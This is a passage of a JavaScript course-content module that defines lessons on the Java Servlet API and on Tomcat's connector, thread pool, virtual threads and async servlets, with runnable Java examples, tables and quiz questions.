import { lesson } from '../mk.js';

export default {
'servlet-api': lesson({
  min: 24,
  learn: ['Explain what a servlet is and who calls it', 'Follow a request from the socket to doGet and back', 'Read path, parameters, headers and body correctly', 'Say when a response is committed and what that forbids', 'Avoid shared mutable state in a servlet', 'Place Spring’s DispatcherServlet in this picture'],
  met: ['Request', 'Who acts', 'Result'],
  boxes: [['client', 'Client', 'globe', 'browser, curl'], ['tomcat', 'Container', 'server', 'Tomcat'], ['servlet', 'Servlet', 'code', 'one instance'], ['resp', 'Response', 'doc', 'status, headers, body']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'WHAT HAPPENS', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'What is underneath @GetMapping?',
      p: ['You write a method with `@GetMapping("/orders")`, start the application and a browser gets JSON. Somewhere a socket was opened, bytes were split into a method, a path and headers, a thread was chosen, and your method was called. Spring does only the last part of this. Everything before it is done by a **servlet container**, usually Tomcat, through an interface that is almost as old as Java: the Servlet API.',
        'That is why stack traces end in `HttpServlet.service` and why `HttpServletRequest` can be a parameter of any controller. If you know the few rules of this layer, a whole class of puzzles goes away: the empty body, the 405, the “response already committed”, the field that shows another user’s data.'],
      c: ['key', 'Spring MVC is one servlet running in a container. The container owns sockets, threads and HTTP parsing.'], on: ['tomcat', 'servlet'], f: [['client', 'tomcat', 'good', 'HTTP'], ['tomcat', 'servlet', 'good', 'service()']], o: { mem: { c: ['socket', '→ Tomcat', '→ DispatcherServlet', '→ your controller'], hl: [1, 2] } }, note: 'at jakarta.servlet.http.HttpServlet.service(HttpServlet.java)', m: ['GET /orders', 'Tomcat', 'your method'], hub: [['rest', 'http-anatomy']] },
    { tag: 'THEORY', n: 'The contract', h: 'You write the class, the container calls it',
      p: ['A servlet is an object that implements `jakarta.servlet.Servlet`: `init(ServletConfig)`, `service(ServletRequest, ServletResponse)` and `destroy()`. In practice you extend `HttpServlet`, which splits `service` by HTTP method into `doGet`, `doPost`, `doPut`, `doDelete` and, since Servlet 6.1, `doPatch`. You never create the request or the response; the container passes both in.',
        'The specification is only a set of interfaces plus rules. Tomcat, Jetty and others implement it, so the same class runs in each of them. This is the same idea as JDBC: the API belongs to everybody, the driver to one vendor. On the class path you therefore need the API at compile time, and the container brings its own copy at run time (Maven scope `provided` in a WAR).'],
      c: ['key', 'Servlet = interface in the specification. Container = the implementation that calls it.'], on: ['servlet'], dim: ['client', 'resp'], o: { mem: { c: ['init(config)', 'service(req, resp) × n', 'destroy()'], hl: [1] } }, note: 'public class HelloServlet extends HttpServlet { protected void doGet(req, resp) … }', m: ['any', 'container', 'calls service()'] },
    { tag: 'CONCEPT', n: 'Life cycle', h: 'One instance, many threads',
      p: ['The container creates **one** instance per servlet declaration, calls `init()` once and then `service()` for each request, from many threads at the same time. `destroy()` comes when the application stops. By default creation happens at the first request; with `loadOnStartup = 1` it happens at start-up, so that a configuration error shows at deployment and not at the first customer.',
        'If `init()` throws a `ServletException` or `UnavailableException`, the servlet is not put into service. After `destroy()` the container waits for running requests for a while only. Expensive things (pools, parsed templates) belong in `init()` or, better, in objects that are created once outside and passed in. Opening them in `doGet` would repeat the cost at every request.'],
      c: ['warn', 'init once, service in parallel, destroy once. There is no instance per request.'], on: ['tomcat', 'servlet'], o: { mem: { c: ['1 × new', '1 × init', 'thread-1 service', 'thread-2 service', '1 × destroy'], hl: [2, 3] } }, note: '@WebServlet(urlPatterns = "/hello", loadOnStartup = 1)', m: ['first one', 'init, then service', 'instance stays'] },
    { tag: 'PROBLEM', n: 'Shared fields', h: 'The field that belongs to everybody',
      p: ['`private String user;` in a servlet, set at the start of `doGet` and read at the end, works on your machine. In production two requests overlap: Ann’s thread writes `ann`, Bob’s thread writes `bob`, Ann’s thread reads `bob`. Ann sees the basket of Bob. No exception, no log line, and no test with one user finds it.',
        'The rule: request data lives in **local variables**, in parameters or in request attributes. Fields may hold only what is immutable or thread-safe: configuration, a `DataSource`, a `LongAdder`. Precisely the same rule applies to Spring controllers and services, because they are singletons that are called by the same threads. The old `SingleThreadModel` interface that promised a cure was removed in Servlet 6.0.'],
      c: ['warn', 'A field in a servlet or singleton bean is shared by all users at once.'], bad: ['servlet'], o: { mem: { c: ['T1: user = ann', 'T2: user = bob', 'T1: reads bob ✗'], hl: [2] } }, note: 'private String user;   // data leak under load', m: ['2 at once', 'one field', 'wrong user'] },
    { tag: 'CODE', n: 'A whole server', h: 'Tomcat in forty lines',
      p: ['On the right a Tomcat runs inside an ordinary `main` method, exactly the way Spring Boot does it. `addContext("/shop", null)` creates an application with the **context path** `/shop`; the servlet is mapped to `/hello/*`. Port 0 asks the operating system for a free port, so the program never collides with anything.',
        'Then a client sends requests. Look at the output: the request path is split into `contextPath` + `servletPath` + `pathInfo`. `DELETE` was never overridden, so `HttpServlet` answers **405 Method Not Allowed** and lists the allowed methods. `HEAD` works for free: `HttpServlet` derives it from `doGet` and throws the body away. An unmapped path gives 404 from the container, without any code of yours.'],
      c: ['tip', 'requestURI = contextPath + servletPath + pathInfo. The query string is separate.'], on: ['client', 'tomcat', 'servlet', 'resp'], f: [['client', 'tomcat', 'good', 'GET'], ['tomcat', 'servlet', 'good', 'doGet'], ['servlet', 'resp', 'good', '200']], o: { mem: { c: ['/shop', '/hello', '/a/b', '?x=1'], hl: [0, 1, 2] } }, note: 'ctx.addServletMappingDecoded("/hello/*", "hello");', m: ['/shop/hello/a/b', 'doGet', '200'] },
    { tag: 'CONCEPT', n: 'URL mapping', h: 'Four kinds of pattern, one winner',
      p: ['There are only four forms: exact (`/hello`), prefix (`/api/*`), extension (`*.jsp`) and the default `/`. The order of the search is fixed and independent of the order of declaration: exact match first, then the **longest** prefix, then the extension, finally the default servlet. `/api/*/items` is not a pattern with a wildcard in the middle; it is simply an exact path with a star in it.',
        'Spring Boot maps its `DispatcherServlet` to `/`, so it receives everything which no other servlet wants, and does the finer matching (`/orders/{id}`) itself. Mapping to `/*` instead would be a classic mistake: it also catches `*.jsp`, so a forward to a JSP would come back to the dispatcher and end in an endless loop.'],
      c: ['key', 'Exact → longest prefix → extension → default. Order of declaration is irrelevant.'], on: ['tomcat'], o: { mem: { c: ['exact /hello', 'prefix /api/*', 'extension *.jsp', 'default /'], hl: [0] } }, note: 'DispatcherServlet → "/"     (not "/*")', m: ['/api/x', 'prefix wins', 'one servlet'],
      table: [['Pattern', 'Matches', 'servletPath / pathInfo for a hit'], ['/hello', 'only /hello', '/hello / null'], ['/api/*', '/api, /api/, /api/a/b', '/api / /a/b'], ['*.do', '/x/y.do', '/x/y.do / null'], ['/', 'all the rest', 'whole path / null']] },
    { tag: 'THEORY', n: 'Reading the request', h: 'Parameters, headers, attributes, body',
      p: ['`getParameter("q")` returns a decoded string from the query string **or** from a form body, `null` if it is missing and `""` if it is there without a value. `getParameterValues` is for repeated names. `getHeader` ignores case. `getAttribute` is something else entirely: server-side objects which filters and servlets hand on to one another within a request. The client can neither see nor set them.',
        'The body is a stream and can be read **once**: either `getReader()` or `getInputStream()`, not both. For `application/x-www-form-urlencoded` the first call of `getParameter` reads the body itself; a JSON body is never parsed into parameters. That is why a logging filter which reads the body leaves the controller with nothing, unless it wraps the request and keeps a copy.'],
      c: ['warn', 'The request body is a one-way stream. Whoever reads it first has it.'], on: ['servlet'], f: [['client', 'servlet', 'good', 'body']], o: { mem: { c: ['getParameter: client text', 'getAttribute: server object', 'getReader: once'], hl: [2] } }, note: 'String q = req.getParameter("q");   // null, "" or text', m: ['?q=tea', 'getParameter', '"tea"'] },
    { tag: 'PROBLEM', n: 'Encoding', h: 'Why é becomes Ã©',
      p: ['A form sends `n=%C3%A9`, the UTF-8 bytes of `é`. The browser does not say which charset it used. The specification then prescribes **ISO-8859-1** for form bodies, so `getParameter("n")` returns the two characters `Ã©`. The query string does not have the problem: Tomcat decodes it as UTF-8. In the response it is the same: without a charset `getWriter()` writes ISO-8859-1 and turns `€` into `?`.',
        'The cure is one line before anything is read: `req.setCharacterEncoding("UTF-8")`, usually in a filter, or once for the application with `<request-character-encoding>` in `web.xml`. Spring Boot registers a `CharacterEncodingFilter` with UTF-8 for you, which is why you never see this in Boot and always when you write a bare servlet. JSON is not affected; it is UTF-8 by definition.'],
      c: ['warn', 'setCharacterEncoding has an effect only before the first parameter is read.'], bad: ['servlet'], on: ['tomcat'], o: { mem: { c: ['%C3%A9', 'read as Latin-1 → Ã©', 'read as UTF-8 → é'], hl: [1] } }, note: 'req.setCharacterEncoding("UTF-8");  resp.setContentType("text/html;charset=UTF-8");', m: ['POST n=é', 'Latin-1', 'Ã©'] },
    { tag: 'CONCEPT', n: 'Committed', h: 'Headers go first, and then it is too late',
      p: ['Status line and headers travel before the body. The container collects your output in a buffer (8 KB in Tomcat). As soon as the buffer is full, or you call `flushBuffer()`, the status and headers go out and the response is **committed**. From then on `setStatus` and `setHeader` are ignored silently, and `sendRedirect` or `sendError` throw an `IllegalStateException`.',
        'This explains a strange picture: the client gets **200** with half a JSON document, while the log contains a stack trace. The error came after the first 8 KB; the 200 was already on the wire. `getWriter()` and `getOutputStream()` are also alternatives: after one, the other throws an `IllegalStateException`.'],
      c: ['key', 'After the first flush the status is final. Decide success or failure before you write.'], on: ['resp'], bad: ['servlet'], f: [['servlet', 'resp', 'good', '8 KB'], ['resp', 'client', 'bad', '200 is out']], o: { mem: { c: ['setStatus ✓', 'flush → committed', 'setStatus ignored', 'sendRedirect ✗'], hl: [1] } }, note: 'IllegalStateException: Cannot call sendRedirect() after the response has been committed', m: ['large body', 'error halfway', '200 + fragment'] },
    { tag: 'THEORY', n: 'Forward or redirect', h: 'One request or two',
      p: ['`getRequestDispatcher("/WEB-INF/item.jsp").forward(req, resp)` passes the **same** request on inside the server. The browser notices nothing, the address stays, and request attributes are still there. `resp.sendRedirect("/orders/5")` sends status 302 and a `Location` header; the browser then makes a **second** request, with a new address and without the old attributes.',
        'Hence the pattern **Post/Redirect/Get**: after a successful POST you redirect to a page with GET. If the user presses F5, the GET is repeated, not the order. For a page that is only rendered, forward. An `include` lies between the two: it inserts the output of another resource and continues afterwards.'],
      c: ['tip', 'After a change: redirect. To render the view: forward.'], on: ['tomcat', 'servlet'], f: [['servlet', 'tomcat', 'good', 'forward'], ['servlet', 'client', 'good', '302']], o: { mem: { c: ['forward: 1 request, same URL', 'redirect: 2 requests, new URL'], hl: [1] } }, note: 'POST /orders → 302 Location: /orders/5 → GET /orders/5', m: ['POST', 'sendRedirect', 'new GET'], hub: [['rest', 'http-methods']] },
    { tag: 'CONCEPT', n: 'Registration', h: 'web.xml, annotation, code',
      p: ['There are three ways of saying which servlet answers where. `web.xml` in `WEB-INF` is the oldest and can override the others without recompiling. `@WebServlet("/hello")` on the class has existed since Servlet 3.0 (2009); the container scans the classes at start-up. And in code: `servletContext.addServlet("hello", new HelloServlet())` inside a `ServletContainerInitializer`.',
        'The last one is what frameworks use. `spring-web` contains a `SpringServletContainerInitializer`; the container finds it through the `ServiceLoader` mechanism and it registers the `DispatcherServlet`. That is how a Spring WAR gets by without a `web.xml`. In Spring Boot you simply declare a bean of type `ServletRegistrationBean`, or put `@ServletComponentScan` on the application if you want `@WebServlet` to be noticed.'],
      c: ['warn', 'In an embedded Spring Boot server @WebServlet is ignored without @ServletComponentScan.'], on: ['tomcat', 'servlet'], o: { mem: { c: ['web.xml', '@WebServlet', 'ServletContext.addServlet', 'ServletRegistrationBean'], hl: [3] } }, note: 'META-INF/services/jakarta.servlet.ServletContainerInitializer', m: ['start-up', 'initializer', 'servlet mapped'] },
    { tag: 'BRIDGE', n: 'DispatcherServlet', h: 'One servlet for everything',
      p: ['Writing a class for every URL, parsing parameters by hand and building JSON by hand does not scale. So Spring MVC uses the **front controller** pattern: a single servlet, mapped to `/`, which looks for the fitting controller method, converts the arguments, calls it and writes the result. Struts and JSF do the same with a servlet of their own.',
        'You still meet the API below: in filters (Spring Security is one large filter), with file downloads through `HttpServletResponse`, in `request.getRemoteAddr()` behind a proxy, and in tests with `MockHttpServletRequest`. Spring WebFlux is the exception: it can run without the Servlet API, on Netty.'],
      c: ['key', 'Spring MVC = one servlet that distributes requests to methods.'], on: ['tomcat', 'servlet'], f: [['client', 'tomcat', 'good', ''], ['tomcat', 'servlet', 'good', '"/"']], o: { mem: { c: ['DispatcherServlet', '→ HandlerMapping', '→ @GetMapping method', '→ JSON'], hl: [0] } }, note: 'DispatcherServlet extends FrameworkServlet extends HttpServletBean extends HttpServlet', m: ['GET /orders/5', 'front controller', 'getOrder(5)'] },
    { tag: 'VERSION', n: 'javax to jakarta', h: 'Which version am I on?',
      p: ['Until Servlet 4.0 the package was `javax.servlet`, from 5.0 on it is `jakarta.servlet`. The classes are the same, the names are not, so a library for one world does not run in the other. Tomcat 9 speaks `javax` (4.0), Tomcat 10.1 speaks Servlet 6.0 and Tomcat 11 speaks 6.1. Spring Boot 2 belongs to the first group, Boot 3 and 4 to the second.',
        'Servlet 6.0 removed old things such as `SingleThreadModel`, `HttpUtils` and `isRequestedSessionIdFromUrl`. Servlet 6.1 added `doPatch`, `sendRedirect` with a choice of status, and removed the references to the SecurityManager. If you read an answer on the internet with `import javax.servlet`, replace the package first and only then look for other differences.'],
      c: ['warn', 'ClassNotFoundException: javax.servlet.Filter means: library for Tomcat 9 in a Tomcat 10+ world.'], on: ['tomcat'], v: 'Servlet 6.1', o: { mem: { c: ['Tomcat 9: javax, 4.0', 'Tomcat 10.1: jakarta, 6.0', 'Tomcat 11: jakarta, 6.1'], hl: [2] } }, note: 'import jakarta.servlet.http.HttpServlet;', m: ['Boot 4', 'Tomcat 11', 'Servlet 6.1'] },
    { tag: 'RECAP', n: 'The rules', h: 'What to remember',
      p: ['A servlet is a class with a life cycle that a container controls. One instance serves all requests in parallel, so keep state out of fields. The request is read once, the response is final once it is committed, and a mapping is found by fixed precedence and not by order.',
        'In an interview the question is often “What happens between the browser and your controller?”. Say: the connector accepts the connection, a worker thread parses the request, the context is chosen by path, the filter chain runs, then the `DispatcherServlet` finds the method. That answer shows that you know the layer which the framework hides.'],
      c: ['key', 'Connector → context → filters → servlet → controller.'], on: ['client', 'tomcat', 'servlet', 'resp'], o: { mem: { c: ['connector', 'context', 'filters', 'DispatcherServlet', 'controller'], hl: [3] } }, note: 'one instance · many threads · no request data in fields', m: ['each', 'container', 'response'],
      table: [['Symptom', 'Cause'], ['405', 'doXxx not overridden'], ['404 with the right servlet', 'context path forgotten'], ['Ã© instead of é', 'form body read as ISO-8859-1'], ['empty body in the controller', 'a filter has read the stream'], ['200 with half a document', 'exception after commit'], ['data of another user', 'request data in a field']] },
  ],
  code: { title: 'JAVA', name: 'Main.java', lib: 'Tomcat 11 (tomcat-embed-core)', src: `import jakarta.servlet.http.*;
import org.apache.catalina.startup.Tomcat;
import java.io.IOException;
import java.net.URI;
import java.net.http.*;
import java.nio.file.Files;

public class Main {
  static class HelloServlet extends HttpServlet {
    @Override public void init() { System.out.println("init"); }
    @Override protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
      resp.setContentType("text/plain;charset=UTF-8");
      resp.getWriter().print("context=" + req.getContextPath() + " servlet=" + req.getServletPath()
          + " pathInfo=" + req.getPathInfo() + " x=" + req.getParameter("x"));
    }
    @Override public void destroy() { System.out.println("destroy"); }
  }

  public static void main(String[] args) throws Exception {
    Tomcat tomcat = new Tomcat();
    tomcat.setBaseDir(Files.createTempDirectory("tomcat").toString());
    tomcat.setPort(0);                                   // any free port
    tomcat.getConnector();                               // creates the HTTP connector
    var ctx = tomcat.addContext("/shop", null);
    Tomcat.addServlet(ctx, "hello", new HelloServlet());
    ctx.addServletMappingDecoded("/hello/*", "hello");
    tomcat.start();

    String base = "http://localhost:" + tomcat.getConnector().getLocalPort();
    call("GET", base, "/shop/hello/a/b?x=1");
    call("GET", base, "/shop/hello");
    call("HEAD", base, "/shop/hello");
    call("DELETE", base, "/shop/hello");
    call("GET", base, "/shop/nothing");
    tomcat.stop();
    tomcat.destroy();
  }

  static void call(String method, String base, String path) throws Exception {
    var request = HttpRequest.newBuilder(URI.create(base + path)).method(method, HttpRequest.BodyPublishers.noBody()).build();
    var r = HttpClient.newHttpClient().send(request, HttpResponse.BodyHandlers.ofString());
    String body = r.statusCode() == 200 ? r.body() : "allow=" + r.headers().firstValue("Allow").orElse("-");
    System.out.println(method + " " + path + " -> " + r.statusCode() + " " + body);
  }
}`, out: `init
GET /shop/hello/a/b?x=1 -> 200 context=/shop servlet=/hello pathInfo=/a/b x=1
GET /shop/hello -> 200 context=/shop servlet=/hello pathInfo=null x=null
HEAD /shop/hello -> 200 
DELETE /shop/hello -> 405 allow=GET, HEAD, OPTIONS
GET /shop/nothing -> 404 allow=-
destroy` },
  codes: [
    { title: 'JAVA', name: 'Committed.java', lib: 'Tomcat 11 (tomcat-embed-core)', note: 'Encoding of form bodies, and what is still possible after the response is committed.', src: `import jakarta.servlet.http.*;
import org.apache.catalina.startup.Tomcat;
import java.io.IOException;
import java.net.URI;
import java.net.http.*;
import java.nio.file.Files;

public class Committed {
  static class Form extends HttpServlet {
    @Override protected void doPost(HttpServletRequest req, HttpServletResponse resp) throws IOException {
      if (req.getRequestURI().endsWith("/utf8")) req.setCharacterEncoding("UTF-8");
      resp.setContentType("text/plain;charset=UTF-8");
      resp.getWriter().print(req.getParameter("n"));
    }
    @Override protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
      resp.getWriter().print("first part");
      System.out.println("committed: " + resp.isCommitted());
      resp.flushBuffer();
      System.out.println("committed: " + resp.isCommitted());
      resp.setStatus(500);                               // silently ignored
      System.out.println("status: " + resp.getStatus());
      try { resp.sendRedirect("/elsewhere"); } catch (IllegalStateException e) { System.out.println(e.getMessage()); }
      try { resp.getOutputStream(); } catch (IllegalStateException e) { System.out.println(e.getMessage()); }
    }
  }

  public static void main(String[] args) throws Exception {
    Tomcat tomcat = new Tomcat();
    tomcat.setBaseDir(Files.createTempDirectory("tomcat").toString());
    tomcat.setPort(0);
    tomcat.getConnector();
    var ctx = tomcat.addContext("", null);
    Tomcat.addServlet(ctx, "form", new Form());
    ctx.addServletMappingDecoded("/form/*", "form");
    tomcat.start();
    String base = "http://localhost:" + tomcat.getConnector().getLocalPort();
    var client = HttpClient.newHttpClient();
    for (String path : new String[]{"/form/plain", "/form/utf8"}) {
      var post = HttpRequest.newBuilder(URI.create(base + path)).header("Content-Type", "application/x-www-form-urlencoded")
          .POST(HttpRequest.BodyPublishers.ofString("n=%C3%A9")).build();
      System.out.println(path + " -> " + client.send(post, HttpResponse.BodyHandlers.ofString()).body());
    }
    var r = client.send(HttpRequest.newBuilder(URI.create(base + "/form")).build(), HttpResponse.BodyHandlers.ofString());
    System.out.println("client got " + r.statusCode() + ": " + r.body());
    tomcat.stop();
    tomcat.destroy();
  }
}`, out: `/form/plain -> Ã©
/form/utf8 -> é
committed: false
committed: true
status: 200
Cannot call sendRedirect() after the response has been committed
getWriter() has already been called for this response
client got 200: first part` },
    { title: 'JAVA', name: 'SharedField.java', note: 'The overlap of two requests, played out by hand on one thread, so that the result is always the same.', src: `import java.util.*;

class BasketServlet {
  private String user;                              // shared by all requests
  private final Map<String, String> baskets = Map.of("ann", "tea", "bob", "drill");

  void begin(String name) { user = name; }          // start of doGet
  String end() { return baskets.get(user); }        // end of doGet, after a database call
  String whole(String name) {                       // local variable: one per call
    String mine = name;
    return baskets.get(mine);
  }
}

public class SharedField {
  public static void main(String[] args) {
    BasketServlet servlet = new BasketServlet();    // the container creates exactly one
    servlet.begin("ann");                           // thread 1
    servlet.begin("bob");                           // thread 2 comes in between
    System.out.println("ann sees: " + servlet.end());   // thread 1 goes on
    System.out.println("bob sees: " + servlet.end());
    System.out.println("with a local variable ann sees: " + servlet.whole("ann"));
  }
}`, out: `ann sees: drill
bob sees: drill
with a local variable ann sees: tea` },
    { title: 'XML', name: 'WEB-INF/web.xml', src: `<web-app xmlns="https://jakarta.ee/xml/ns/jakartaee" version="6.1">
  <request-character-encoding>UTF-8</request-character-encoding>
  <response-character-encoding>UTF-8</response-character-encoding>
  <servlet>
    <servlet-name>hello</servlet-name>
    <servlet-class>com.shop.HelloServlet</servlet-class>
    <load-on-startup>1</load-on-startup>
  </servlet>
  <servlet-mapping>
    <servlet-name>hello</servlet-name>
    <url-pattern>/hello/*</url-pattern>
  </servlet-mapping>
</web-app>` },
  ],
  quiz: [
    ['How many instances of a servlet does the container create per declaration?', ['One per request', 'One', 'One per thread', 'One per session'], 1, 'All threads call service() on the same object.'],
    ['What does HttpServlet answer if doDelete is not overridden?', ['404', '500', '405', '200 with an empty body'], 2, 'The default implementation of doDelete sends 405.'],
    ['What happens with setStatus(500) after the response has been committed?', ['It is ignored', 'The client gets a second status line', 'An IOException', 'The body is deleted'], 0, 'The status line has already been sent.'],
  ],
  cheat: ['Servlet: init once, service in parallel, destroy once; one instance.', 'requestURI = contextPath + servletPath + pathInfo.', 'Mapping: exact → longest prefix → extension → “/”.', 'getParameter: query or form; attributes: server-side only; body: once.', 'Set UTF-8 before the first getParameter.', 'Committed: status and headers are final, sendRedirect throws.', 'Forward = same request; redirect = 302 and a new request.', 'DispatcherServlet is a servlet mapped to “/”.'],
}),

'web-containers': lesson({
  min: 23,
  learn: ['Name the parts of Tomcat and what each does', 'Explain maxThreads, maxConnections and acceptCount', 'Estimate throughput with Little’s law', 'Compare WAR deployment with an embedded server', 'Say what virtual threads and async servlets change', 'Set timeouts, proxy headers and graceful shutdown'],
  met: ['Load', 'Bottleneck', 'Effect'],
  boxes: [['client', 'Clients', 'user', 'connections'], ['conn', 'Connector', 'globe', 'acceptor + poller'], ['pool', 'Worker threads', 'cpu', 'maxThreads = 200'], ['app', 'Application', 'code', 'servlets, Spring']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'STATE', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'The CPU is at 5 %, and nobody gets an answer',
      p: ['Monday, 10 o’clock: the shop does not react any more. The CPU is bored, there is enough memory, the log is silent. A thread dump shows 200 threads called `http-nio-8080-exec-…`, all waiting for the same slow payment service. The 201st customer waits for a thread, not for the CPU.',
        'To understand this you must know the container between socket and servlet: who accepts connections, how many requests run at once, where the others queue, and when one is refused. These are four numbers. They decide whether a slow neighbour makes your application slow as well or takes it down.'],
      c: ['key', 'In the classic model each running request occupies one thread, even when it only waits.'], bad: ['pool'], on: ['conn'], f: [['client', 'conn', 'good', ''], ['conn', 'pool', 'bad', 'none free']], o: { mem: { c: ['200 of 200 threads busy', 'CPU 5 %', 'requests queue'], hl: [0] } }, note: '"http-nio-8080-exec-87" … waiting on socket read (payment service)', m: ['201 requests', 'threads', 'standstill'] },
    { tag: 'THEORY', n: 'Inside Tomcat', h: 'Connector outside, containers inside',
      p: ['Tomcat has two halves. **Coyote** is the connector: it listens on the port, speaks HTTP/1.1 or HTTP/2 and turns bytes into requests. **Catalina** is the servlet container, nested like a Russian doll: `Engine` → `Host` (a virtual host name) → `Context` (one web application) → `Wrapper` (one servlet). **Jasper** is the JSP compiler, a servlet of its own.',
        'Each level has a pipeline of **valves**, Tomcat’s internal relatives of the filters: access log, error page, evaluation of the proxy headers. In the code of the last lesson you have seen it: `tomcat.getConnector()`, `tomcat.addContext("/shop", …)`, `Tomcat.addServlet(ctx, …)`. With Spring Boot there is one host and one context, usually with the empty path.'],
      c: ['key', 'Connector = network. Engine, Host, Context, Wrapper = who is responsible for the URL.'], on: ['conn', 'app'], o: { mem: { c: ['Connector', 'Engine', 'Host', 'Context /shop', 'Wrapper hello'], hl: [3] } }, note: 'Service { Connector*, Engine { Host { Context { Wrapper } } } }', m: ['GET /shop/hello', 'Context', 'Wrapper'] },
    { tag: 'CONCEPT', n: 'The NIO connector', h: 'Connections are cheap, requests are not',
      p: ['An **acceptor** thread takes new connections. A **poller** watches thousands of them with a `Selector` (see the NIO lesson) and does nothing as long as they are silent. Only when bytes of a request arrive does the connection get a **worker thread**, and it keeps it until the response is written. Then the connection goes back to the poller: keep-alive costs no thread.',
        'So “200 threads” does not mean “200 users”. Between two clicks a user occupies a connection at the most. What counts is the number of requests that are **running at the same moment**. The name shows where you are: `http-nio-8080-exec-7` is worker number 7 of the connector on port 8080.'],
      c: ['tip', 'An idle keep-alive connection costs a few kilobytes, a running request costs a thread.'], on: ['conn', 'pool'], f: [['client', 'conn', 'good', '8192 idle'], ['conn', 'pool', 'good', 'data is there']], o: { mem: { c: ['acceptor: 1', 'poller: 1', 'worker: 10 … 200'], hl: [2] } }, note: 'org.apache.coyote.http11.Http11NioProtocol', m: ['5000 connections', '40 active', '40 threads'], hub: [['rest', 'http-versions']] },
    { tag: 'THEORY', n: 'Four numbers', h: 'Where requests wait, and when one is refused',
      p: ['`maxThreads` (200) limits requests being processed. `maxConnections` (8192) limits open connections; beyond it the acceptor pauses. `acceptCount` (100) is the queue of the operating system for connections nobody has accepted yet. When this is full too, the client sees “connection refused” or a timeout. `connectionTimeout` (60 s in Tomcat, 20 s in its sample `server.xml`) is how long Tomcat waits for the request after connecting.',
        'The unpleasant thing: between the 201st request and the first refusal there is a very large waiting room. Requests pile up in it, and the customer has long given up when theirs is finally processed. A **smaller** limit that quickly answers 503 is often better than a long queue. In Spring Boot the keys are `server.tomcat.threads.max`, `…max-connections`, `…accept-count`.'],
      c: ['warn', 'A long queue does not save requests. It turns an overload into timeouts.'], on: ['conn'], bad: ['pool'], o: { mem: { c: ['200 running', '+ up to 8192 connected', '+ 100 in the backlog', 'then refused'], hl: [1] } }, note: 'server.tomcat.threads.max=200   server.tomcat.accept-count=100', m: ['overload', 'queue', 'late answers'],
      table: [['Setting', 'Default', 'Limits'], ['threads.max', '200', 'running requests'], ['threads.min-spare', '10', 'threads kept ready'], ['max-connections', '8192', 'open connections'], ['accept-count', '100', 'queue of the operating system'], ['keep-alive-timeout', '= connectionTimeout', 'idle time between two requests']] },
    { tag: 'CONCEPT', n: 'Little’s law', h: 'Threads = requests per second × seconds',
      p: ['On average, the number of requests in the system equals arrival rate times time spent: `L = λ · W`. 500 requests per second at 100 ms each need 50 threads. If the payment service becomes slow and each request takes 2 s, the same load needs 1000. With 200 threads you manage only `200 / 2 s = 100` requests per second, and the rest queue.',
        'So you need not guess the pool size. Measure rate and duration at peak time, add reserve, and check whether what is behind it can keep up: 200 threads and a connection pool of 10 means that 190 threads wait for a database connection. More threads would only move the queue, not shorten it.'],
      c: ['key', 'Latency is the enemy of throughput: ten times slower means ten times more threads.'], on: ['pool'], o: { mem: { c: ['500/s × 0.1 s = 50', '500/s × 2 s = 1000', 'max 200 / 2 s = 100/s'], hl: [2] } }, note: 'L = λ · W', m: ['500/s', '2 s each', '1000 threads needed'], hub: [['sys', 'stateless-tier']] },
    { tag: 'CODE', n: 'Two threads, four requests', h: 'Seeing the limit with your own eyes',
      p: ['The program on the right starts Tomcat twice. The first time with `maxThreads = 2`, and sends four requests at once; each of them sleeps for a while. The servlet counts how many are in it at the same time. The answer is 2, whatever the CPU could do; the other two wait in the queue of the pool.',
        'The second time Tomcat gets a `StandardVirtualThreadExecutor`. Now all four are in the servlet at once, since each request has its own virtual thread and there is no pool that could run out. The code of the servlet has not changed. In Spring Boot it is a single line: `spring.threads.virtual.enabled=true` (Java 21 or newer).'],
      c: ['tip', 'Platform threads: the pool is the limit. Virtual threads: the next resource is the limit.'], on: ['pool', 'app'], o: { mem: { c: ['maxThreads 2 → 2 at once', 'virtual → 4 at once'], hl: [1] } }, note: 'spring.threads.virtual.enabled=true', m: ['4 at once', '2 threads', '2 waiting'] },
    { tag: 'TRADE-OFF', n: 'Virtual threads', h: 'The limit moves, it does not vanish',
      p: ['With virtual threads a waiting request costs hardly anything, so the 200 are no longer a natural limit. This is wonderful for an application that waits for other services. But the pool was also an unintended **protection**: now 5000 requests can reach the database pool of 10 connections at the same time, and time out there.',
        'So limit deliberately where it is scarce: by the connection pool, a `Semaphore` or a bulkhead per external service, and by rate limiting at the edge. For work that really uses the CPU virtual threads bring nothing; there the number of cores decides. `ThreadLocal` caches of large objects lose their point too, since the threads are not reused.'],
      c: ['warn', 'Without a thread limit you must put the limit where the resource is scarce.'], on: ['pool'], bad: ['app'], v: 'Java 21', o: { mem: { c: ['5000 virtual threads', '→ 10 DB connections', '→ 4990 waiting'], hl: [2] } }, note: 'Semaphore payment = new Semaphore(50);', m: ['5000 at once', 'DB pool 10', 'timeouts there'] },
    { tag: 'CONCEPT', n: 'Async servlets', h: 'Giving the thread back early',
      p: ['Since Servlet 3.0 a servlet can call `req.startAsync()` and leave `service()` without finishing the response. The worker thread goes back to the pool; later any thread writes the answer and calls `complete()`. Spring hides it behind return types: `CompletableFuture<T>`, `DeferredResult<T>`, `SseEmitter`, `StreamingResponseBody`.',
        'This pays off when many clients **wait for an event**: long polling, server-sent events, WebSocket. For ordinary requests it was the remedy against too few threads; with virtual threads you get the same effect with simple blocking code. Every filter and servlet on the way must be marked `asyncSupported`, otherwise `startAsync` throws an `IllegalStateException`.'],
      c: ['tip', 'Async for open connections that wait for events; virtual threads for ordinary blocking calls.'], on: ['conn', 'app'], dim: ['pool'], v: 'Servlet 3.0', o: { mem: { c: ['startAsync()', 'thread free', '… event …', 'complete()'], hl: [1] } }, note: 'AsyncContext ac = req.startAsync();  …  ac.complete();', m: ['1000 waiting', '0 threads', 'event → response'], hub: [['rest', 'websockets-sse']] },
    { tag: 'CONCEPT', n: 'WAR', h: 'The application moves into the server',
      p: ['The classic way: operations installs a Tomcat, you deliver a `shop.war`, and it is put into `webapps/`. The archive has a fixed shape: `WEB-INF/classes` for your classes, `WEB-INF/lib` for libraries, and everything outside `WEB-INF` can be fetched by the browser. The file name becomes the context path; `ROOT.war` means the empty one.',
